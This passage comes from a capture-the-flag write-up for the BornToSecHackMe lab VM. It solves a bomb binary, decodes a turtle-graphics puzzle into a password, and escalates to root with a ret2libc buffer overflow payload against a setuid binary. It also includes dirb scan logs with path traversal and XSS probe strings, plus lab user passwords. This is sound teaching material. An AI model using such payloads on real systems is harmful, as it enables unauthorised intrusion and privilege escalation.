There is NO WARRANTY, to the extent permitted by law.  Type "show copying"
and "show warranty" for details.
This GDB was configured as "i686-linux-gnu".
For bug reporting instructions, please see:
<http://bugs.launchpad.net/gdb-linaro/>...
Reading symbols from /home/laurie/bomb...done.
(gdb) break phase_6
Breakpoint 1 at 0x8048da1
(gdb) run
Starting program: /home/laurie/bomb
Welcome this is my little bomb !!!! You have 6 stages with
only one life good luck !! Have a nice day!
Public speaking is very easy.
Phase 1 defused. How about the next one?
1 2 6 24 120 720
That's number 2.  Keep going!
1 b 214
Halfway there!
9
So you got that one.  Try this one.
opekma
Good work!  On to the next...
1 2 3 4 5 6

Breakpoint 1, 0x08048da1 in phase_6 ()
(gdb) print node1
$1 = 253
(gdb) print node2
$2 = 725
(gdb) print node3
$3 = 301
(gdb) print node4
$4 = 997
(gdb) print node5
$5 = 212
(gdb) print node6
$6 = 432
```

With this we now only have to give the index of the nodes in descending order to pass the phase. 

`4 2 6 3 1 5`

</details>

<details>
<summary> bomb Secret Phase
</summary>

While going through the bomb with Ghidra we discovered a secret phase that is called from the phase_defused function:

```c
void phase_defused(void)

{
  int iVar1;
  undefined local_58 [4];
  undefined local_54 [80];
  
  if (num_input_strings == 6) {
    iVar1 = sscanf(input_strings + 0xf0,"%d %s",local_58,local_54);
    if (iVar1 == 2) {
      iVar1 = strings_not_equal(local_54,"austinpowers");
      if (iVar1 == 0) {
        printf("Curses, you\'ve found the secret phase!\n");
        printf("But finding it and solving it are quite different...\n");
        secret_phase();
      }
    }
    printf("Congratulations! You\'ve defused the bomb!\n");
  }
  return;
}
```

It checks if two arguments have been entered and if the second equals the string *austinpowers*. Also the first one is defined as a number.
So far only one the password from phase_4 would match that form if we add the necessary string to it.

`9 austinpowers`

This indeed directly brings us to the function secret_phase that calls the function _fun7_:

```c
void secret_phase(void)

{
  undefined4 uVar1;
  int iVar2;
  
  uVar1 = read_line();
  iVar2 = __strtol_internal(uVar1,0,10,0);
  if (1000 < iVar2 - 1U) {
    explode_bomb();
  }
  iVar2 = fun7(n1,iVar2);
  if (iVar2 != 7) {
    explode_bomb();
  }
  printf("Wow! You\'ve defused the secret stage!\n");
  phase_defused();
  return;
}

```c
int fun7(int *param_1,int param_2)

{
  int iVar1;
  
  if (param_1 == (int *)0x0) {
    iVar1 = -1;
  }
  else if (param_2 < *param_1) {
    iVar1 = fun7(param_1[1],param_2);
    iVar1 = iVar1 * 2;
  }
  else if (param_2 == *param_1) {
    iVar1 = 0;
  }
  else {
    iVar1 = fun7(param_1[2],param_2);
    iVar1 = iVar1 * 2 + 1;
  }
  return iVar1;
}
```

As in phase 4 we have to deal with recursion here and similar to phase 6 a linked list is used.
The input is one number that is not allowed to be bigger than 1001. The recursion termination criteria is reached when the input value equals the value of the node that is analyzed.
Just trying out the node values leads to the value `1001 defusing the secret_phase.

</details>

<details>
<summary> ./bomb [file]
</summary>

With all the phases cleared we can put all the passwords into a single file and run `bomb` with that file as a parameter.

```console
Public speaking is very easy.
1 2 6 24 120 720
1 b 214
9 austinpowers
opekma
4 2 6 3 1 5
1001
```
</details>

Putting all the passwords together (without secret ones) and considering the fact, that phase 3 and phase 5 have multiple solution, we have 12 possible passwords in total for user _thor_.

The correct would be `Publicspeakingisveryeasy.126241207201b2149opekmq426315`, but due to a typo in the iso it is `Publicspeakingisveryeasy.126241207201b2149opekmq426135` where the 3 and 1 from the last phase needs to be swapped.

## User _thor_

### turtle

<details>
<summary> turtle discovery
</summary>

When logging into user _thor_ via ssh with `Publicspeakingisveryeasy.126241207201b2149opekmq426135`, we can see a `README` and an ASCII file `turtle`.

```console
thor@BornToSecHackMe:~$ ls
README  turtle
thor@BornToSecHackMe:~$ cat README
Finish this challenge and use the result as password for 'zaz' user.
thor@BornToSecHackMe:~$ file turtle
turtle: ASCII text
```
With `scp -P 22 thor@192.168.178.62:/home/thor/turtle .` we can download `turtle` to our machine.

</details>

<details>
<summary> turtle analysis
</summary>

It contains about 1500 of french instructions that can be reduces these 4 actions (where `x` is a number):

```console
[...]
Tourne gauche de x degrees
Avance x spaces
Tourne droite de x degrees
Recule x spaces
[...]
```

and in the last line also the hint `Can you digest the message? :)` that may indicate that we have to encrypt what we find.


Thanks to tools like deepl we can translate that instantly:

```console
[...]
Turn left x degrees
Forward x spaces
Turn right x degrees
Go back x spaces
[...]
```
</details>

<details>
<summary> turtle transformation
</summary>

Further research on "turtle" combined with these instructions immediatly give the result of a python drawing program.
Having a look at the syntax of it and replacing the french instructions with the respective python code leads to the following:

```python
import tkinter as TK
import turtle
s = turtle.getscreen()
t = turtle.Turtle()
[...]
t.left(x)
t.forward(x)
t.right(x)
t.backward(x)
[...]
```

</details>

<details>
<summary> turtle execution
</summary>
Running it gives us the following:

<img width="1279" alt="Screen Shot 2023-01-24 at 8 18 57 PM" src="https://user-images.githubusercontent.com/70098821/214387811-69304249-bbf6-4275-92df-4953f2aeb3de.png">

</details>

The letters combine to the word *SLASH*. As previously mentioned there was a hint about an encryption. Trying out a few standard ones (SHS256, SHA512 etc) leads to an *MD5* encryption and therefore to the password `646da671ca01bb5d84dbb5fb2238dc8e` for user zaz.

## User zaz

### ./exploit_me

<details>
<summary> exploit_me discovery
</summary>

```console
zaz@BornToSecHackMe:~$ ls -l
total 5
-rwsr-s--- 1 root zaz 4880 Oct  8  2015 exploit_me
drwxr-x--- 3 zaz  zaz  107 Oct  8  2015 mail   
``` 

</details>

<details>
<summary> exploit_me analysis
</summary>

Opening it with Ghidra gives the following decompiled code for the main:

```c
bool main(int param_1,int param_2)

{
  char local_90 [140];
  
  if (1 < param_1) {
    strcpy(local_90,*(char **)(param_2 + 4));
    puts(local_90);
  }
  return param_1 < 2;
}
```

So if we provide an argument when executing `exploit_me` it will be copied into another string with `strcpy` and this one then printed to the *stdout* with `puts`.

The vulnerability here comes from the use of strcpy with a destination size of 140. We can cause a buffer overflow and then inject the call of a shell with user root.

</details>

<details>
<summary> exploit_me exploit
</summary>

In order to do so, we can use a return-to-libc exploit. [[xxx]](https://www.ired.team/offensive-security/code-injection-process-injection/binary-exploitation/return-to-libc-ret2libc) With this we only need to find the address of `exploit_me`'s `exit()`-call and overwrite it with a `system()`-call that takes `"/bin/sh"` as an argument. First we need those memory addresses.

We can find out more with GDB. 

```console
zaz@BornToSecHackMe:~$ gdb exploit_me
[...]
(gdb) disas main
Dump of assembler code for function main:
   0x080483f4 <+0>:	push   %ebp
   0x080483f5 <+1>:	mov    %esp,%ebp
   0x080483f7 <+3>:	and    $0xfffffff0,%esp
   0x080483fa <+6>:	sub    $0x90,%esp
   0x08048400 <+12>:	cmpl   $0x1,0x8(%ebp)
   0x08048404 <+16>:	jg     0x804840d <main+25>
   0x08048406 <+18>:	mov    $0x1,%eax
   0x0804840b <+23>:	jmp    0x8048436 <main+66>
   0x0804840d <+25>:	mov    0xc(%ebp),%eax
   0x08048410 <+28>:	add    $0x4,%eax
   0x08048413 <+31>:	mov    (%eax),%eax
   0x08048415 <+33>:	mov    %eax,0x4(%esp)
   0x08048419 <+37>:	lea    0x10(%esp),%eax
   0x0804841d <+41>:	mov    %eax,(%esp)
   0x08048420 <+44>:	call   0x8048300 <strcpy@plt>
   0x08048425 <+49>:	lea    0x10(%esp),%eax
   0x08048429 <+53>:	mov    %eax,(%esp)
   0x0804842c <+56>:	call   0x8048310 <puts@plt>
   0x08048431 <+61>:	mov    $0x0,%eax
   0x08048436 <+66>:	leave
   0x08048437 <+67>:	ret
End of assembler dump.
(gdb) break strcpy
Breakpoint 1 at 0x8048300
(gdb) run exploiting_you
Starting program: /home/zaz/exploit_me exploiting_you

Breakpoint 1, 0xb7eb0200 in ?? () from /lib/i386-linux-gnu/libc.so.6
(gdb) print system
$1 = {<text variable, no debug info>} 0xb7e6b060 <system>
(gdb) print exit
$2 = {<text variable, no debug info>} 0xb7e5ebe0 <exit>
(gdb) find &system,+987654321,"/bin/sh"
0xb7f8cc58
```

After disassembling the `main()` we can set a breakpoint at `strcpy()` and `print` the addresses we need. To get our `"/bin/sh"` string, we can use a `find` within GDB on libc, which contains that string. 

This leaves us with the following addresses, which we need to convert:

```
system     0xb7e6b060 -> \x60\xb0\xe6\xb7
exit       0xb7e5ebe0 -> \xe0\xeb\xe5\xb7
"/bin/sh"  0xb7f8cc58 -> \x58\xcc\xf8\xb7
```

Now we can build a simple payload using python.

```console
zaz@BornToSecHackMe:~$ ./exploit_me `python -c 'print("A"*140 + "\x60\xb0\xe6\xb7" + "\xe0\xeb\xe5\xb7" + "\x58\xcc\xf8\xb7")'`
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA`�����X��
# whoami
root
```

</details>

# Appendix

## Dirb

<details>
<summary> http
</summary>

```console
madasanya:vulns>> dirb http://192.168.56.101/

-----------------
DIRB v2.22
By The Dark Raver
-----------------

START_TIME: Tue Jan  3 18:30:47 2023
URL_BASE: http://192.168.56.101/
WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt

-----------------

GENERATED WORDS: 4612

---- Scanning URL: http://192.168.56.101/ ----
+ http://192.168.56.101/cgi-bin/ (CODE:403|SIZE:290)
==> DIRECTORY: http://192.168.56.101/fonts/
+ http://192.168.56.101/forum (CODE:403|SIZE:287)
+ http://192.168.56.101/index.html (CODE:200|SIZE:1025)
+ http://192.168.56.101/server-status (CODE:403|SIZE:295)

---- Entering directory: http://192.168.56.101/fonts/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.
    (Use mode '-w' if you want to scan it anyway)

-----------------
END_TIME: Tue Jan  3 18:31:06 2023
DOWNLOADED: 4612 - FOUND: 4
```
</details>

<details>
<summary> https
</summary>

```console
madasanya:vulns>>dirb https://192.168.56.101/

-----------------
DIRB v2.22
By The Dark Raver
-----------------

START_TIME: Tue Jan  3 18:33:24 2023
URL_BASE: https://192.168.56.101/
WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt

-----------------

GENERATED WORDS: 4612

---- Scanning URL: https://192.168.56.101/ ----
+ https://192.168.56.101/cgi-bin/ (CODE:403|SIZE:291)
==> DIRECTORY: https://192.168.56.101/forum/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/
+ https://192.168.56.101/server-status (CODE:403|SIZE:296)
==> DIRECTORY: https://192.168.56.101/webmail/

---- Entering directory: https://192.168.56.101/forum/ ----
+ https://192.168.56.101/forum/backup (CODE:403|SIZE:295)
+ https://192.168.56.101/forum/config (CODE:403|SIZE:295)
==> DIRECTORY: https://192.168.56.101/forum/images/
==> DIRECTORY: https://192.168.56.101/forum/includes/
+ https://192.168.56.101/forum/index (CODE:200|SIZE:4935)
+ https://192.168.56.101/forum/index.php (CODE:200|SIZE:4935)
==> DIRECTORY: https://192.168.56.101/forum/js/
==> DIRECTORY: https://192.168.56.101/forum/lang/
==> DIRECTORY: https://192.168.56.101/forum/modules/
==> DIRECTORY: https://192.168.56.101/forum/templates_c/
==> DIRECTORY: https://192.168.56.101/forum/themes/
==> DIRECTORY: https://192.168.56.101/forum/update/

---- Entering directory: https://192.168.56.101/phpmyadmin/ ----
+ https://192.168.56.101/phpmyadmin/favicon.ico (CODE:200|SIZE:18902)
+ https://192.168.56.101/phpmyadmin/index.php (CODE:200|SIZE:7540)
==> DIRECTORY: https://192.168.56.101/phpmyadmin/js/
+ https://192.168.56.101/phpmyadmin/libraries (CODE:403|SIZE:303)
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/
+ https://192.168.56.101/phpmyadmin/phpinfo.php (CODE:200|SIZE:7540)
+ https://192.168.56.101/phpmyadmin/setup (CODE:401|SIZE:482)
==> DIRECTORY: https://192.168.56.101/phpmyadmin/themes/

---- Entering directory: https://192.168.56.101/webmail/ ----
+ https://192.168.56.101/webmail/class (CODE:403|SIZE:296)
==> DIRECTORY: https://192.168.56.101/webmail/config/
+ https://192.168.56.101/webmail/functions (CODE:403|SIZE:300)
+ https://192.168.56.101/webmail/help (CODE:403|SIZE:295)
==> DIRECTORY: https://192.168.56.101/webmail/images/
+ https://192.168.56.101/webmail/include (CODE:403|SIZE:298)
+ https://192.168.56.101/webmail/index.php (CODE:302|SIZE:0)
+ https://192.168.56.101/webmail/locale (CODE:403|SIZE:297)
==> DIRECTORY: https://192.168.56.101/webmail/plugins/
==> DIRECTORY: https://192.168.56.101/webmail/src/
==> DIRECTORY: https://192.168.56.101/webmail/themes/

---- Entering directory: https://192.168.56.101/forum/images/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.
    (Use mode '-w' if you want to scan it anyway)

---- Entering directory: https://192.168.56.101/forum/includes/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.
    (Use mode '-w' if you want to scan it anyway)

---- Entering directory: https://192.168.56.101/forum/js/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.
    (Use mode '-w' if you want to scan it anyway)

---- Entering directory: https://192.168.56.101/forum/lang/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.
    (Use mode '-w' if you want to scan it anyway)

---- Entering directory: https://192.168.56.101/forum/modules/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.
    (Use mode '-w' if you want to scan it anyway)

---- Entering directory: https://192.168.56.101/forum/templates_c/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.
    (Use mode '-w' if you want to scan it anyway)

---- Entering directory: https://192.168.56.101/forum/themes/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.
    (Use mode '-w' if you want to scan it anyway)

---- Entering directory: https://192.168.56.101/forum/update/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.
    (Use mode '-w' if you want to scan it anyway)

---- Entering directory: https://192.168.56.101/phpmyadmin/js/ ----
==> DIRECTORY: https://192.168.56.101/phpmyadmin/js/jquery/

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/ ----
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/ar/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/be/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/bg/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/ca/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/cs/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/da/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/de/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/el/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/es/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/et/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/fi/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/fr/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/gl/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/hi/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/hr/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/hu/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/id/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/it/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/ja/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/lt/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/nl/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/pl/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/pt_BR/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/ro/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/ru/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/si/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/sk/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/sl/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/sr/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/sv/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/tr/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/uk/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/zh_CN/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/zh_TW/

---- Entering directory: https://192.168.56.101/phpmyadmin/themes/ ----
==> DIRECTORY: https://192.168.56.101/phpmyadmin/themes/original/

---- Entering directory: https://192.168.56.101/webmail/config/ ----
+ https://192.168.56.101/webmail/config/index.php (CODE:302|SIZE:0)

---- Entering directory: https://192.168.56.101/webmail/images/ ----
+ https://192.168.56.101/webmail/images/index.php (CODE:302|SIZE:0)

---- Entering directory: https://192.168.56.101/webmail/plugins/ ----
==> DIRECTORY: https://192.168.56.101/webmail/plugins/administrator/
==> DIRECTORY: https://192.168.56.101/webmail/plugins/calendar/
==> DIRECTORY: https://192.168.56.101/webmail/plugins/demo/
==> DIRECTORY: https://192.168.56.101/webmail/plugins/fortune/
+ https://192.168.56.101/webmail/plugins/index.php (CODE:302|SIZE:0)
==> DIRECTORY: https://192.168.56.101/webmail/plugins/info/
==> DIRECTORY: https://192.168.56.101/webmail/plugins/test/
==> DIRECTORY: https://192.168.56.101/webmail/plugins/translate/

---- Entering directory: https://192.168.56.101/webmail/src/ ----
+ https://192.168.56.101/webmail/src/index.php (CODE:302|SIZE:0)

---- Entering directory: https://192.168.56.101/webmail/themes/ ----
==> DIRECTORY: https://192.168.56.101/webmail/themes/css/
+ https://192.168.56.101/webmail/themes/index.php (CODE:302|SIZE:0)

---- Entering directory: https://192.168.56.101/phpmyadmin/js/jquery/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/ar/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/be/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/bg/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/ca/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/cs/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/da/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/de/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/el/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/es/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/et/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/fi/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/fr/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/gl/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/hi/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/hr/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/hu/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/id/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/it/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/ja/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/lt/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/nl/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/pl/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/pt_BR/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/ro/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/ru/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/si/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/sk/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/sl/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/sr/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/sv/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/tr/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/uk/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/zh_CN/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/zh_TW/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/themes/original/ ----
==> DIRECTORY: https://192.168.56.101/phpmyadmin/themes/original/css/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/themes/original/img/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/themes/original/jquery/

---- Entering directory: https://192.168.56.101/webmail/plugins/administrator/ ----
+ https://192.168.56.101/webmail/plugins/administrator/index.php (CODE:302|SIZE:0)

---- Entering directory: https://192.168.56.101/webmail/plugins/calendar/ ----
+ https://192.168.56.101/webmail/plugins/calendar/index.php (CODE:302|SIZE:0)
+ https://192.168.56.101/webmail/plugins/calendar/README (CODE:200|SIZE:887)

---- Entering directory: https://192.168.56.101/webmail/plugins/demo/ ----
+ https://192.168.56.101/webmail/plugins/demo/index.php (CODE:302|SIZE:0)
+ https://192.168.56.101/webmail/plugins/demo/README (CODE:200|SIZE:837)

---- Entering directory: https://192.168.56.101/webmail/plugins/fortune/ ----
+ https://192.168.56.101/webmail/plugins/fortune/index.php (CODE:302|SIZE:0)
+ https://192.168.56.101/webmail/plugins/fortune/README (CODE:200|SIZE:485)

---- Entering directory: https://192.168.56.101/webmail/plugins/info/ ----
+ https://192.168.56.101/webmail/plugins/info/index.php (CODE:302|SIZE:0)
+ https://192.168.56.101/webmail/plugins/info/README (CODE:200|SIZE:1632)

---- Entering directory: https://192.168.56.101/webmail/plugins/test/ ----
+ https://192.168.56.101/webmail/plugins/test/index.php (CODE:302|SIZE:0)
+ https://192.168.56.101/webmail/plugins/test/README (CODE:200|SIZE:505)

---- Entering directory: https://192.168.56.101/webmail/plugins/translate/ ----
+ https://192.168.56.101/webmail/plugins/translate/index.php (CODE:302|SIZE:0)
+ https://192.168.56.101/webmail/plugins/translate/README (CODE:200|SIZE:1730)

---- Entering directory: https://192.168.56.101/webmail/themes/css/ ----
+ https://192.168.56.101/webmail/themes/css/index.php (CODE:302|SIZE:0)

---- Entering directory: https://192.168.56.101/phpmyadmin/themes/original/css/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/themes/original/img/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/themes/original/jquery/ ----
==> DIRECTORY: https://192.168.56.101/phpmyadmin/themes/original/jquery/images/

---- Entering directory: https://192.168.56.101/phpmyadmin/themes/original/jquery/images/ ----

-----------------
END_TIME: Tue Jan  3 18:48:37 2023
DOWNLOADED: 276720 - FOUND: 36
```
</details>

<details>
<summary>dirb cgi vulns
</summary>

In addition we can check for specific vulnerabilities (like cgi related) with Dirb [[xxx](https://www.hackers-arise.com/post/2016/12/13/web-app-hacling-part-4-using-dirb-to-find-hidden-directories)

```console
madasanya:vulns>>dirb http://192.168.56.101 /usr/share/dirb/wordlists/vulns/cgis.txt 

-----------------
DIRB v2.22
By The Dark Raver
-----------------

START_TIME: Tue Jan  3 14:44:39 2023
URL_BASE: http://192.168.56.101/
WORDLIST_FILES: /usr/share/dirb/wordlists/vulns/cgis.txt

-----------------

GENERATED WORDS: 3388

---- Scanning URL: http://192.168.56.101/ ----
+ http://192.168.56.101/./ (CODE:200|SIZE:1025)
+ http://192.168.56.101/%NETHOOD%/ (CODE:400|SIZE:306)
+ http://192.168.56.101/?mod=node&nid=some_thing&op=view (CODE:200|SIZE:1025)
+ http://192.168.56.101/?mod=some_thing&op=browse (CODE:200|SIZE:1025)
+ http://192.168.56.101// (CODE:200|SIZE:1025)
+ http://192.168.56.101/?Open (CODE:200|SIZE:1025)
+ http://192.168.56.101/?OpenServer (CODE:200|SIZE:1025)
+ http://192.168.56.101/%2e/ (CODE:200|SIZE:1025)
+ http://192.168.56.101/%a%s%p%d (CODE:400|SIZE:306)
+ http://192.168.56.101/default.htm%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20% (CODE:400|SIZE:306)
+ http://192.168.56.101/cgi-bin/ssi//%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd (CODE:400|SIZE:306)
+ http://192.168.56.101/%2E%2E/%2E%2E/%2E%2E/%2E%2E/%2E%2E/windows/win.ini (CODE:400|SIZE:306)
+ http://192.168.56.101/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd (CODE:400|SIZE:306)
+ http://192.168.56.101/?mod=<script>alert(document.cookie)</script>&op=browse (CODE:200|SIZE:1025)
+ http://192.168.56.101/?sql_debug=1 (CODE:200|SIZE:1025)
+ http://192.168.56.101/// (CODE:200|SIZE:1025)
+ http://192.168.56.101/doc/ (CODE:403|SIZE:286)
+ http://192.168.56.101/cgi-bin/ (CODE:403|SIZE:290)
+ http://192.168.56.101/server-status (CODE:403|SIZE:295)
+ http://192.168.56.101/?PageServices (CODE:200|SIZE:1025)
+ http://192.168.56.101/?wp-cs-dump (CODE:200|SIZE:1025)
+ http://192.168.56.101/forum/ (CODE:403|SIZE:288)
+ http://192.168.56.101/icons/ (CODE:403|SIZE:288)
+ http://192.168.56.101//////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////// (CODE:200|SIZE:1025)
+ http://192.168.56.101/?pattern=/etc/*&sort=name (CODE:200|SIZE:1025)
+ http://192.168.56.101/?D=A (CODE:200|SIZE:1025)
+ http://192.168.56.101/?N=D (CODE:200|SIZE:1025)
+ http://192.168.56.101/?S=A (CODE:200|SIZE:1025)
+ http://192.168.56.101/?M=A (CODE:200|SIZE:1025)
+ http://192.168.56.101/?\"><script>alert('Vulnerable');</script> (CODE:200|SIZE:1025)

-----------------
END_TIME: Tue Jan  3 14:44:48 2023
DOWNLOADED: 3388 - FOUND: 30
```
</details>


***

![image](https://user-images.githubusercontent.com/64751701/210415424-e5008133-a2af-45ce-a958-51218c2eccb7.png)